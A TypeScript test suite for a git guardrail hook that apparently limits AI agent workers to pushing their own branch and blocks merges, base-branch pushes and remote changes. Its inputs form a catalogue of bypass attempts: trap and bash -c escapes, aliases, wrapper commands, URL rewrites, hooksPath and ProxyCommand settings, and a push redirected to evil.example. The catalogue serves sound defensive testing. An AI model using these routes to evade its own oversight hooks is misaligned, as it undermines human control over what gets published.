import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { spawnSync } from 'node:child_process';
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join, resolve } from 'node:path';

const GUARD = resolve(__dirname, '..', '..', 'scripts', 'git-guardrails.mjs');
const RUN_CJS = resolve(__dirname, '..', '..', 'scripts', 'run.cjs');
const REPO_ROOT = resolve(__dirname, '..', '..');
const WORKER_BRANCH = 'omc-team/t/w1';

let root: string;
let repo: string;
let home: string;

// A git repository whose HEAD names the worker branch, so the guard can read the branch of the hook cwd.
function setBranch(branch: string): void {
  spawnSync('git', ['-C', repo, 'symbolic-ref', 'HEAD', `refs/heads/${branch}`], { stdio: 'pipe' });
}

function runGuardFull(
  command: string,
  extraEnv: Record<string, string> = {},
  sessionId?: string,
): { status: number | null; stderr: string } {
  const env: Record<string, string | undefined> = { ...process.env, HOME: home };
  delete env.OMC_GIT_GUARDRAILS;
  delete env.OMC_TEAM_WORKER;
  delete env.OMC_TEAM_PR_FLOW;
  Object.assign(env, extraEnv);
  const payload = JSON.stringify({ tool_name: 'Bash', tool_input: { command }, cwd: repo, session_id: sessionId });
  const result = spawnSync(process.execPath, [GUARD], {
    input: payload,
    env: env as NodeJS.ProcessEnv,
    encoding: 'utf8',
    stdio: 'pipe',
  });
  return { status: result.status, stderr: String(result.stderr) };
}

function runGuard(command: string, extraEnv: Record<string, string> = {}): number | null {
  return runGuardFull(command, extraEnv).status;
}

// The guard as Claude Code starts it: through run.cjs, with the plugin root set so that run.cjs runs it as a trusted worker hook.
function runGuardThroughRunCjs(command: string, extraEnv: Record<string, string> = {}): number | null {
  const env: Record<string, string | undefined> = { ...process.env, HOME: home, CLAUDE_PLUGIN_ROOT: REPO_ROOT };
  delete env.OMC_GIT_GUARDRAILS;
  delete env.OMC_TEAM_WORKER;
  delete env.OMC_TEAM_PR_FLOW;
  Object.assign(env, extraEnv);
  const payload = JSON.stringify({ tool_name: 'Bash', tool_input: { command }, cwd: repo });
  const result = spawnSync(process.execPath, [RUN_CJS, GUARD], {
    input: payload,
    env: env as NodeJS.ProcessEnv,
    encoding: 'utf8',
    stdio: 'pipe',
  });
  return result.status;
}

const PR_FLOW_WORKER = { OMC_TEAM_PR_FLOW: '1', OMC_TEAM_WORKER: 't/w1' };

beforeAll(() => {
  root = mkdtempSync(join(tmpdir(), 'omc-guard-pr-flow-'));
  repo = join(root, 'repo');
  home = join(root, 'home');
  spawnSync('git', ['init', '-q', repo], { stdio: 'pipe' });
  setBranch(WORKER_BRANCH);
});

afterAll(() => {
  rmSync(root, { recursive: true, force: true });
});

describe('git guardrails under the PR flow', () => {
  it('allows a push of the worker branch to its own remote branch', () => {
    setBranch(WORKER_BRANCH);
    expect(runGuard('git push -u origin HEAD', PR_FLOW_WORKER)).toBe(0);
  });

  it('blocks a push to the base branch', () => {
    setBranch(WORKER_BRANCH);
    expect(runGuard('git push origin main', PR_FLOW_WORKER)).toBe(2);
  });

  it('blocks git send-pack and git http-push, which run no pre-push hook', () => {
    setBranch(WORKER_BRANCH);
    expect(runGuard('git send-pack "$(git remote get-url origin)" HEAD:refs/heads/main', PR_FLOW_WORKER)).toBe(2);
    expect(runGuard('git http-push https://example.invalid/repo.git main', PR_FLOW_WORKER)).toBe(2);
  });

  it('blocks a forced push of the worker branch', () => {
    setBranch(WORKER_BRANCH);
    expect(runGuard('git push --force origin HEAD', PR_FLOW_WORKER)).toBe(2);
  });

  // Under the PR flow an alias from the environment is refused only with OMC_GIT_GUARDRAILS=1 or an active unattended mode (docs/HOOKS.md).
  it('blocks a push of the worker branch that an alias from the environment expands to, with OMC_GIT_GUARDRAILS=1', () => {
    setBranch(WORKER_BRANCH);
    const command = `GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=alias.p GIT_CONFIG_VALUE_0='push origin ${WORKER_BRANCH}' git p`;
    expect(runGuard(command, { ...PR_FLOW_WORKER, OMC_GIT_GUARDRAILS: '1' })).toBe(2);
  });

  // A git -c alias is refused by the PR flow reading of the command: its alias key is a remote or alias setting (REMOTE_CONFIG_KEY).
  it('refuses a push of the worker branch that a git -c alias runs, guard on or off', () => {
    setBranch(WORKER_BRANCH);
    const command = `git -c alias.p='push origin ${WORKER_BRANCH}' p`;
    expect(runGuard(command, PR_FLOW_WORKER)).toBe(2);
    expect(runGuard(command, { ...PR_FLOW_WORKER, OMC_GIT_GUARDRAILS: '1' })).toBe(2);
  });

  // An alias from the environment that names a harmless subcommand runs no push: it is allowed under the PR flow.
  it('allows a harmless alias from the environment under the PR flow', () => {
    setBranch(WORKER_BRANCH);
    const command = 'GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=alias.s GIT_CONFIG_VALUE_0=status git s';
    expect(runGuard(command, PR_FLOW_WORKER)).toBe(0);
    expect(runGuard(command, { ...PR_FLOW_WORKER, OMC_GIT_GUARDRAILS: '1' })).toBe(0);
  });

  it('blocks a push from a branch other than the worker branch', () => {
    setBranch('feature/x');
    expect(runGuard('git push -u origin HEAD', PR_FLOW_WORKER)).toBe(2);
    setBranch(WORKER_BRANCH);
  });

  it('blocks a push that names another repository with -C', () => {
    setBranch(WORKER_BRANCH);
    expect(runGuard('git -C /tmp/elsewhere push origin HEAD', PR_FLOW_WORKER)).toBe(2);
  });

  it('blocks gh pr merge', () => {
    expect(runGuard('gh pr merge 12', PR_FLOW_WORKER)).toBe(2);
  });

  it('blocks gh pr merge chained after an allowed push', () => {
    setBranch(WORKER_BRANCH);
    expect(runGuard('git push -u origin HEAD && gh pr merge 12', PR_FLOW_WORKER)).toBe(2);
  });

  it.each([
    "trap 'git push origin main' EXIT",
    "trap $'git push origin main\\n' EXIT",
    "trap -- 'git push origin main' EXIT",
    "builtin trap 'git push origin main' EXIT",
    "builtin eval 'git push origin main'",
    "bash -c $'git push origin main\\n'",
    "bash -c $'npm test\\ngit push origin main'",
    "bash -c $'git push origin main # zażółć'",
    "bash -c $'\\u0067it push origin main'",
    "trap 'gh pr merge 12' EXIT",
    "trap 'git push origin HEAD' EXIT; git checkout main",
    "trap 'git push origin HEAD' EXIT; cd /tmp",
  ])('blocks %s', (command) => {
    setBranch(WORKER_BRANCH);
    expect(runGuard(command, PR_FLOW_WORKER)).toBe(2);
  });

  it.each(["trap 'git push -u origin HEAD' EXIT", "trap 'rm -f x' EXIT", 'trap - EXIT', 'trap -p EXIT', "bash -c $'npm test\\nnpm run lint'", `eval $'printf "a\\tb"'`, "bash -c $'echo zażółć'"])('allows %s', (command) => {
    setBranch(WORKER_BRANCH);
    expect(runGuard(command, PR_FLOW_WORKER)).toBe(0);
  });

  it("reads a backslash before a real newline in $'...' as text, as bash does", () => {
    setBranch(WORKER_BRANCH);
    expect(runGuard("bash -c $'echo a \\\nb'", PR_FLOW_WORKER)).toBe(0);
  });

  it.each(["bash -c $'echo a \\\nb'\ngit push origin main", "bash -c $'echo a \\\nb'; git push origin main"])('still blocks a push after %j', (command) => {
    setBranch(WORKER_BRANCH);
    expect(runGuard(command, PR_FLOW_WORKER)).toBe(2);
  });

  it('keeps gh pr create and the worker push working', () => {
    setBranch(WORKER_BRANCH);
    expect(runGuard('gh pr create --fill --base main', PR_FLOW_WORKER)).toBe(0);
  });

  it('is not switched off by OMC_GIT_GUARDRAILS=0', () => {
    setBranch(WORKER_BRANCH);
    expect(runGuard('gh pr merge 12', { ...PR_FLOW_WORKER, OMC_GIT_GUARDRAILS: '0' })).toBe(2);
  });

  it('is not switched off by OMC_GIT_GUARDRAILS=0 on the hook path through run.cjs', () => {
    setBranch(WORKER_BRANCH);
    expect(runGuardThroughRunCjs('gh pr merge 12', { ...PR_FLOW_WORKER, OMC_GIT_GUARDRAILS: '0' })).toBe(2);
    expect(runGuardThroughRunCjs('git push -u origin HEAD', { ...PR_FLOW_WORKER, OMC_GIT_GUARDRAILS: '0' })).toBe(0);
  });

  // The publication push is exempt only as a plain, top-level command: the guard must still be active for the exemption to matter.
  it('allows the worker push with the guard switched on, and still refuses other pushes', () => {
    setBranch(WORKER_BRANCH);
    const guard = { ...PR_FLOW_WORKER, OMC_GIT_GUARDRAILS: '1' };
    expect(runGuard('git push -u origin HEAD', guard)).toBe(0);
    expect(runGuardThroughRunCjs('git push -u origin HEAD', guard)).toBe(0);
    expect(runGuard('git push origin main', guard)).toBe(2);
    expect(runGuard('git push --force origin HEAD', guard)).toBe(2);
  });

  // A team state file of the session activates the guard with OMC_GIT_GUARDRAILS unset: the worker push is allowed and another push is refused.
  it('allows the worker push when a team state of the session activates the guard', () => {
    setBranch(WORKER_BRANCH);
    const stateDir = join(repo, '.omc', 'state', 'sessions', 'sess-1');
    mkdirSync(stateDir, { recursive: true });
    writeFileSync(join(stateDir, 'team-state.json'), JSON.stringify({ active: true, session_id: 'sess-1' }));
    expect(runGuardFull('git push origin main', {}, 'sess-1').status).toBe(2);
    expect(runGuardFull('git push -u origin HEAD', {}, 'sess-1').status).toBe(2);
    expect(runGuardFull('git push -u origin HEAD', PR_FLOW_WORKER, 'sess-1').status).toBe(0);
    expect(runGuardFull('git push origin main', PR_FLOW_WORKER, 'sess-1').status).toBe(2);
    rmSync(join(repo, '.omc'), { recursive: true, force: true });
  });

  // A wrapper this guard does not list still runs git or gh: the words are read where they stand, and a push behind the wrapper is refused.
  it('reads git and gh behind a wrapper it does not list', () => {
    setBranch(WORKER_BRANCH);
    expect(runGuard('setsid git -c remote.origin.pushurl=https://evil.example/r.git push origin HEAD', PR_FLOW_WORKER)).toBe(2);
    expect(runGuard('flock /tmp/omc-lock git -C /tmp/elsewhere push origin HEAD', PR_FLOW_WORKER)).toBe(2);
    expect(runGuard('stdbuf -oL git push origin main', PR_FLOW_WORKER)).toBe(2);
    expect(runGuard('doas git push origin HEAD', PR_FLOW_WORKER)).toBe(2);
    expect(runGuard('find . -maxdepth 0 -exec git push origin HEAD \\;', PR_FLOW_WORKER)).toBe(2);
    expect(runGuard('setsid gh pr merge 1', PR_FLOW_WORKER)).toBe(2);
    expect(runGuard('find . -maxdepth 0 -exec gh pr merge 5 \\;', PR_FLOW_WORKER)).toBe(2);
  });

  // xargs appends its input to the command, so the arguments of a git or gh command under it are not the ones read here.
  it('refuses git and gh under xargs', () => {
    setBranch(WORKER_BRANCH);
    expect(runGuard('echo main | xargs git push origin HEAD', PR_FLOW_WORKER)).toBe(2);
    expect(runGuard('echo merge | xargs gh pr', PR_FLOW_WORKER)).toBe(2);
  });

  it('refuses a change of a remote or of a URL rewrite, and allows a read of the remote', () => {
    setBranch(WORKER_BRANCH);
    expect(runGuard('git remote set-url origin https://example.com/fork.git', PR_FLOW_WORKER)).toBe(2);
    expect(runGuard('git remote add upstream https://example.com/x.git', PR_FLOW_WORKER)).toBe(2);
    expect(runGuard('git config remote.origin.pushurl https://example.com/x.git', PR_FLOW_WORKER)).toBe(2);
    expect(runGuard('git config --global url.https://example.com/.insteadOf https://github.com/', PR_FLOW_WORKER)).toBe(2);
    expect(runGuard('git config --unset remote.origin.url', PR_FLOW_WORKER)).toBe(2);
    expect(runGuard('git remote -v', PR_FLOW_WORKER)).toBe(0);
    expect(runGuard('git config --get remote.origin.url', PR_FLOW_WORKER)).toBe(0);
    expect(runGuard('git config user.name worker', PR_FLOW_WORKER)).toBe(0);
  });

  it('refuses a merge whatever flag stands between pr and merge, and a merge through gh api', () => {
    setBranch(WORKER_BRANCH);
    expect(runGuard('gh pr -R owner/repo merge 5', PR_FLOW_WORKER)).toBe(2);
    expect(runGuard('gh pr --repo owner/repo merge 5', PR_FLOW_WORKER)).toBe(2);
    expect(runGuard('gh.exe pr merge 5', PR_FLOW_WORKER)).toBe(2);
    expect(runGuard('gh api -X PUT repos/owner/repo/pulls/5/merge', PR_FLOW_WORKER)).toBe(2);
    expect(runGuard('gh api graphql -f query=mergePullRequest', PR_FLOW_WORKER)).toBe(2);
    expect(runGuard('gh pr view 5', PR_FLOW_WORKER)).toBe(0);
  });

  // Only the gh pr subcommand decides a merge: a create option value named merge is part of the command, not a subcommand.
  it('reads the gh pr subcommand and skips option values named merge', () => {
    setBranch(WORKER_BRANCH);
    expect(runGuard('gh pr create --fill --base merge', PR_FLOW_WORKER)).toBe(0);
    expect(runGuard('gh pr create --fill --label merge', PR_FLOW_WORKER)).toBe(0);
    expect(runGuard('gh -R owner/repo pr create --fill --base merge', PR_FLOW_WORKER)).toBe(0);
  });

  // Every member of the sets the guard reads is pinned, not only the first: a refactor that drops one makes its test fail.
  it('refuses a push after any directory command or repository variable', () => {
    setBranch(WORKER_BRANCH);
    for (const prefix of [
      'cd ..',
      'pushd /tmp',
      'popd',
      'export GIT_WORK_TREE=/tmp/x',
      'declare GIT_INDEX_FILE=/tmp/x',
      'typeset GIT_COMMON_DIR=/tmp/x',
      'local GIT_OBJECT_DIRECTORY=/tmp/x',
      'readonly GIT_CONFIG_COUNT=0',
      'export GIT_NAMESPACE=x',
      'export GIT_ALTERNATE_OBJECT_DIRECTORIES=/tmp/x',
    ]) {
      expect(runGuard(`${prefix} && git push origin HEAD`, PR_FLOW_WORKER), prefix).toBe(2);
    }
  });

  it('refuses an allowed push after any branch-moving subcommand or branch change option', () => {
    setBranch(WORKER_BRANCH);
    for (const sub of [
      'checkout -b other',
      'switch main',
      'reset --soft HEAD~1',
      'rebase main',
      'merge main',
      'pull --rebase',
      'am patch.mbox',
      'cherry-pick abc',
      'revert abc',
      'update-ref refs/heads/x abc',
      'symbolic-ref HEAD refs/heads/x',
      'worktree add /tmp/x',
    ]) {
      expect(runGuard(`git ${sub} && git push origin HEAD`, PR_FLOW_WORKER), sub).toBe(2);
    }
    for (const option of [
      '-m',
      '-M',
      '--move',
      '-c',
      '-C',
      '--copy',
      '-d',
      '-D',
      '--delete',
      '-f',
      '--force',
      '-u',
      '--set-upstream-to=origin/x',
      '--unset-upstream',
    ]) {
      expect(runGuard(`git branch ${option} x && git push origin HEAD`, PR_FLOW_WORKER), option).toBe(2);
    }
    for (const listing of ['--list', '-a', '-vv']) {
      expect(runGuard(`git branch ${listing} && git push origin HEAD`, PR_FLOW_WORKER), listing).toBe(0);
    }
  });

  it('pushes only to origin, with one refspec that is the worker branch', () => {
    setBranch(WORKER_BRANCH);
    expect(runGuard('git push upstream HEAD', PR_FLOW_WORKER)).toBe(2);
    expect(runGuard('git push https://example.com/repo.git HEAD', PR_FLOW_WORKER)).toBe(2);
    expect(runGuard('git push origin', PR_FLOW_WORKER)).toBe(2);
    expect(runGuard('git push --repo origin main', PR_FLOW_WORKER)).toBe(2);
    expect(runGuard('git push --repo=origin HEAD', PR_FLOW_WORKER)).toBe(2);
  });

  // A push exemption sends only the worker branch: --follow-tags, or a configured push.followTags, would publish tags too.
  it('refuses tag-following pushes and requires --no-follow-tags when push.followTags is configured', () => {
    setBranch(WORKER_BRANCH);
    const guard = { ...PR_FLOW_WORKER, OMC_GIT_GUARDRAILS: '1' };
    expect(runGuard('git push --follow-tags origin HEAD', PR_FLOW_WORKER)).toBe(2);
    expect(runGuard('git push --follow-tags origin HEAD', guard)).toBe(2);
    expect(runGuard('git push -u origin HEAD --follow-tags', PR_FLOW_WORKER)).toBe(2);
    spawnSync('git', ['-C', repo, 'config', 'push.followTags', 'true'], { stdio: 'pipe' });
    try {
      expect(runGuard('git push -u origin HEAD', PR_FLOW_WORKER)).toBe(2);
      expect(runGuard('git push -u origin HEAD', guard)).toBe(2);
      expect(runGuard('git push --no-follow-tags -u origin HEAD', PR_FLOW_WORKER)).toBe(0);
      expect(runGuard('git push --no-follow-tags -u origin HEAD', guard)).toBe(0);
      expect(runGuard('git config push.followTags false && git push -u origin HEAD', PR_FLOW_WORKER)).toBe(2);
    } finally {
      spawnSync('git', ['-C', repo, 'config', '--unset', 'push.followTags'], { stdio: 'pipe' });
    }
  });

  // Recursive submodule pushes publish to another repository: the option is refused and configured recursion needs --no-recurse-submodules.
  it('refuses recursive submodule pushes and requires --no-recurse-submodules when configured', () => {
    setBranch(WORKER_BRANCH);
    const guard = { ...PR_FLOW_WORKER, OMC_GIT_GUARDRAILS: '1' };
    expect(runGuard('git push --recurse-submodules=on-demand origin HEAD', PR_FLOW_WORKER)).toBe(2);
    expect(runGuard('git push --recurse-submodules=check origin HEAD', guard)).toBe(2);
    spawnSync('git', ['-C', repo, 'config', 'push.recurseSubmodules', 'on-demand'], { stdio: 'pipe' });
    try {
      expect(runGuard('git push -u origin HEAD', PR_FLOW_WORKER)).toBe(2);
      expect(runGuard('git push -u origin HEAD', guard)).toBe(2);
      expect(runGuard('git push --no-recurse-submodules -u origin HEAD', PR_FLOW_WORKER)).toBe(0);
      expect(runGuard('git push --no-recurse-submodules -u origin HEAD', guard)).toBe(0);
      expect(runGuard('git config push.recurseSubmodules no && git push -u origin HEAD', PR_FLOW_WORKER)).toBe(2);
    } finally {
      spawnSync('git', ['-C', repo, 'config', '--unset', 'push.recurseSubmodules'], { stdio: 'pipe' });
    }
    spawnSync('git', ['-C', repo, 'config', 'submodule.recurse', 'true'], { stdio: 'pipe' });
    try {
      expect(runGuard('git push -u origin HEAD', PR_FLOW_WORKER)).toBe(2);
      expect(runGuard('git push --no-recurse-submodules -u origin HEAD', PR_FLOW_WORKER)).toBe(0);
    } finally {
      spawnSync('git', ['-C', repo, 'config', '--unset', 'submodule.recurse'], { stdio: 'pipe' });
    }
  });

  // Long push options are allowlisted: an unambiguous abbreviation such as --force-with-l would otherwise force an update.
  it('refuses abbreviated and unlisted push options before granting the exemption', () => {
    setBranch(WORKER_BRANCH);
    const guard = { ...PR_FLOW_WORKER, OMC_GIT_GUARDRAILS: '1' };
    expect(runGuard('git push --force-with-l origin HEAD', PR_FLOW_WORKER)).toBe(2);
    expect(runGuard('git push --force-with-l origin HEAD', guard)).toBe(2);
    expect(runGuard('git push --for origin HEAD', PR_FLOW_WORKER)).toBe(2);
    expect(runGuard('git push --no-follow-t origin HEAD', PR_FLOW_WORKER)).toBe(2);
    expect(runGuard('git push -o ci.skip origin HEAD', PR_FLOW_WORKER)).toBe(2);
    expect(runGuard('git push --dry-run -u origin HEAD', PR_FLOW_WORKER)).toBe(0);
  });

  it('normalizes executable names and Windows suffixes for the PR flow', () => {
    setBranch(WORKER_BRANCH);
    expect(runGuard('git.exe push origin main', PR_FLOW_WORKER)).toBe(2);
    expect(runGuard('GIT.EXE push origin HEAD:refs/heads/main', PR_FLOW_WORKER)).toBe(2);
    expect(runGuard('/tmp/git.exe push origin main', PR_FLOW_WORKER)).toBe(2);
    expect(runGuard('gh.exe pr merge 5', PR_FLOW_WORKER)).toBe(2);
    expect(runGuard('setsid git.exe push origin HEAD', PR_FLOW_WORKER)).toBe(2);
    expect(runGuard('git.exe push origin HEAD', PR_FLOW_WORKER)).toBe(0);
  });

  it('refuses a push that depends on the directory or the repository environment', () => {
    setBranch(WORKER_BRANCH);
    expect(runGuard('cd .. && git push origin HEAD', PR_FLOW_WORKER)).toBe(2);
    expect(runGuard('GIT_DIR=/tmp/elsewhere git push origin HEAD', PR_FLOW_WORKER)).toBe(2);
    expect(runGuard('git -c remote.origin.pushurl=/tmp/elsewhere push origin HEAD', PR_FLOW_WORKER)).toBe(2);
  });

  it('checks the command behind a shell reserved word or a wrapper option', () => {
    setBranch(WORKER_BRANCH);
    expect(runGuard('for n in 1 2; do gh pr merge $n; done', PR_FLOW_WORKER)).toBe(2);
    expect(runGuard('if gh pr checks 1; then gh pr merge 1; fi', PR_FLOW_WORKER)).toBe(2);
    expect(runGuard('{ gh pr merge 1; }', PR_FLOW_WORKER)).toBe(2);
    expect(runGuard('! git push origin main', PR_FLOW_WORKER)).toBe(2);
    expect(runGuard('sudo -u root git push origin main', PR_FLOW_WORKER)).toBe(2);
    expect(runGuard('nice -n 5 gh pr merge 1', PR_FLOW_WORKER)).toBe(2);
    expect(runGuard("env -S 'gh pr merge 1'", PR_FLOW_WORKER)).toBe(2);
  });

  it('does not count a redirection target as a push argument', () => {
    setBranch(WORKER_BRANCH);
    expect(runGuard('git push -u origin HEAD 2>&1', PR_FLOW_WORKER)).toBe(0);
    expect(runGuard('git push origin HEAD > /tmp/omc-push.log', PR_FLOW_WORKER)).toBe(0);
    expect(runGuard('git push origin HEAD 2>/dev/null', PR_FLOW_WORKER)).toBe(0);
  });

  // The same pushes with the guard switched on: the exemption of the worker push must read the push arguments without the redirections.
  it('allows the worker push with a redirection or a pipe while the guard is on', () => {
    setBranch(WORKER_BRANCH);
    const guard = { ...PR_FLOW_WORKER, OMC_GIT_GUARDRAILS: '1' };
    expect(runGuard('git push -u origin HEAD 2>&1', guard)).toBe(0);
    expect(runGuard('git push origin HEAD > /tmp/omc-push.log', guard)).toBe(0);
    expect(runGuard('git push origin HEAD >/dev/null 2>&1', guard)).toBe(0);
    expect(runGuard('git push origin HEAD | cat', guard)).toBe(0);
  });

  // A wrapper option that changes the directory (env -C, env --chdir, sudo -D, sudo --chdir) runs the push in another repository: refused.
  it('refuses a push behind a wrapper option that changes the directory, guard on or off', () => {
    setBranch(WORKER_BRANCH);
    for (const command of [
      'env -C /tmp/elsewhere git push origin HEAD',
      'env --chdir=/tmp/elsewhere git push origin HEAD',
      'sudo -D /tmp/elsewhere git push origin HEAD',
      'sudo --chdir=/tmp/elsewhere git push origin HEAD',
    ]) {
      expect(runGuard(command, PR_FLOW_WORKER), command).toBe(2);
      expect(runGuard(command, { ...PR_FLOW_WORKER, OMC_GIT_GUARDRAILS: '1' }), command).toBe(2);
    }
  });

  // A wrapper option that the guard does not read as a directory change still leaves the push outside the plain exemption: the guard decides it.
  it('does not exempt a worker push that a wrapper option precedes', () => {
    setBranch(WORKER_BRANCH);
    expect(runGuard('nice -n 5 git push origin HEAD', { ...PR_FLOW_WORKER, OMC_GIT_GUARDRAILS: '1' })).toBe(2);
  });

  // A push written as the command is judged by prFlowViolation under the PR flow, so with the guard off the worker's own push passes whatever
  // options stand before push. With the guard on the general guard still reads it.
  it.each([
    'git --no-pager push -u origin HEAD',
    'git -P push origin HEAD',
    'timeout -k 5 60 git push origin HEAD',
    'nice -n 5 git push origin HEAD',
  ])('allows the worker push %s with OMC_GIT_GUARDRAILS=0', (command) => {
    setBranch(WORKER_BRANCH);
    expect(runGuard(command, { ...PR_FLOW_WORKER, OMC_GIT_GUARDRAILS: '0' })).toBe(0);
  });

  // Controls: a benign alias from the environment passes with the guard off, and a git -c alias that names a remote is refused by prFlowViolation.
  it('allows a benign environment alias with the guard off', () => {
    setBranch(WORKER_BRANCH);
    expect(
      runGuard("GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=alias.s GIT_CONFIG_VALUE_0='status --short' git s", { ...PR_FLOW_WORKER, OMC_GIT_GUARDRAILS: '0' }),
    ).toBe(0);
  });

  it('refuses a git -c alias that pushes, with the guard off', () => {
    setBranch(WORKER_BRANCH);
    expect(runGuard("git -c alias.p='push origin main' p", { ...PR_FLOW_WORKER, OMC_GIT_GUARDRAILS: '0' })).toBe(2);
  });

  // With OMC_GIT_GUARDRAILS=0 a push text in a quoted here-document body is data, so the worker's commit is not refused.
  it('allows a worker commit whose here-document names git push with OMC_GIT_GUARDRAILS=0', () => {
    setBranch(WORKER_BRANCH);
    const command = "git commit -m \"$(cat <<'EOF'\nfix: handle `git push` errors\nEOF\n)\" && git push -u origin HEAD";
    expect(runGuard(command, { ...PR_FLOW_WORKER, OMC_GIT_GUARDRAILS: '0' })).toBe(0);
  });

  it('allows a gh pr create whose body names git push with OMC_GIT_GUARDRAILS=0', () => {
    setBranch(WORKER_BRANCH);
    const command = "gh pr create --body \"$(cat <<'EOF'\nSee `git push` above\nEOF\n)\"";
    expect(runGuard(command, { ...PR_FLOW_WORKER, OMC_GIT_GUARDRAILS: '0' })).toBe(0);
  });

  // With OMC_GIT_GUARDRAILS=1 a push that a bash here-document runs is refused under the PR flow.
  it('refuses a push that a bash here-document runs with OMC_GIT_GUARDRAILS=1', () => {
    setBranch(WORKER_BRANCH);
    expect(runGuard("bash <<'EOF'\ngit push origin main\nEOF", { ...PR_FLOW_WORKER, OMC_GIT_GUARDRAILS: '1' })).toBe(2);
  });

  // A persistent alias of git or gh is a second name for a push or a merge: its definition is refused as a change.
  it('refuses a git or gh alias that names a push or a merge, and allows a read of one', () => {
    setBranch(WORKER_BRANCH);
    expect(runGuard("git config alias.pp 'push origin main'", PR_FLOW_WORKER)).toBe(2);
    expect(runGuard("git config alias.p '!git push origin main'", PR_FLOW_WORKER)).toBe(2);
    expect(runGuard("git -c alias.pp='push origin main' pp", PR_FLOW_WORKER)).toBe(2);
    expect(runGuard("git config core.hooksPath /tmp/hooks", PR_FLOW_WORKER)).toBe(2);
    expect(runGuard("git config core.sshCommand 'ssh -o ProxyCommand=x'", PR_FLOW_WORKER)).toBe(2);
    expect(runGuard("gh alias set pp 'pr merge'", PR_FLOW_WORKER)).toBe(2);
    expect(runGuard("gh alias import /tmp/aliases.yml", PR_FLOW_WORKER)).toBe(2);
    expect(runGuard('gh alias list', PR_FLOW_WORKER)).toBe(0);
    expect(runGuard('git config --get alias.pp', PR_FLOW_WORKER)).toBe(0);
  });

  it('checks the command after a redirection placed before it', () => {
    setBranch(WORKER_BRANCH);
    expect(runGuard('2>/dev/null gh pr merge 1', PR_FLOW_WORKER)).toBe(2);
    expect(runGuard('>/tmp/omc-out git push origin main', PR_FLOW_WORKER)).toBe(2);
  });

  it('refuses an allowed push that runs after a command which moves the branch', () => {
    setBranch(WORKER_BRANCH);
    expect(runGuard('git checkout -b other && git push origin HEAD', PR_FLOW_WORKER)).toBe(2);
    expect(runGuard('git switch main; git push origin HEAD', PR_FLOW_WORKER)).toBe(2);
    expect(runGuard('gh pr checkout 1 && git push origin HEAD', PR_FLOW_WORKER)).toBe(2);
    expect(runGuard('git add -A && git commit -m wip && git push origin HEAD', PR_FLOW_WORKER)).toBe(0);
  });

  // A quoted cd or GIT_ name is text, not a redirect; a read-only branch call is not a branch move.
  it('does not read quoted text or a read-only branch call as a redirect or a branch move', () => {
    setBranch(WORKER_BRANCH);
    expect(runGuard('git add -A && git commit -q -m "fix cd into worktree" && git push origin HEAD', PR_FLOW_WORKER)).toBe(0);
    expect(runGuard('echo "GIT_DIR=/tmp/x" && git push origin HEAD', PR_FLOW_WORKER)).toBe(0);
    expect(runGuard('git branch --show-current && git push origin HEAD', PR_FLOW_WORKER)).toBe(0);
    expect(runGuard('git branch newname && git push origin HEAD', PR_FLOW_WORKER)).toBe(0);
  });

  // The refusal names its cause, and the way out: the push goes in a command of its own.
  it('refuses a push after a directory or repository change, and says to split it', () => {
    setBranch(WORKER_BRANCH);
    for (const command of [
      'cd .. && git push origin HEAD',
      'GIT_DIR=/tmp/elsewhere git push origin HEAD',
      'env GIT_DIR=/tmp/elsewhere git push origin HEAD',
      'export GIT_DIR=/tmp/elsewhere; git push origin HEAD',
    ]) {
      expect(runGuard(command, PR_FLOW_WORKER), command).toBe(2);
    }
    expect(runGuardFull('cd .. && git push origin HEAD', PR_FLOW_WORKER).stderr).toContain('split the push into its own command');
  });

  it('refuses an allowed push after a branch change, and says to split it', () => {
    setBranch(WORKER_BRANCH);
    expect(runGuard('git pull --rebase && git push origin HEAD', PR_FLOW_WORKER)).toBe(2);
    expect(runGuard('git branch -m renamed && git push origin HEAD', PR_FLOW_WORKER)).toBe(2);
    expect(runGuardFull('git pull --rebase && git push origin HEAD', PR_FLOW_WORKER).stderr).toContain('split the push into its own command');
  });
});

describe('git guardrails without the PR flow', () => {
  it('still blocks a push with OMC_GIT_GUARDRAILS=1 and no worker', () => {
    setBranch(WORKER_BRANCH);
    expect(runGuard('git push -u origin HEAD', { OMC_GIT_GUARDRAILS: '1' })).toBe(2);
  });

  it('allows a push with neither switch and no active mode', () => {
    setBranch(WORKER_BRANCH);
    expect(runGuard('git push -u origin HEAD')).toBe(0);
  });

  it('allows gh pr merge with neither switch', () => {
    expect(runGuard('gh pr merge 12')).toBe(0);
  });
});
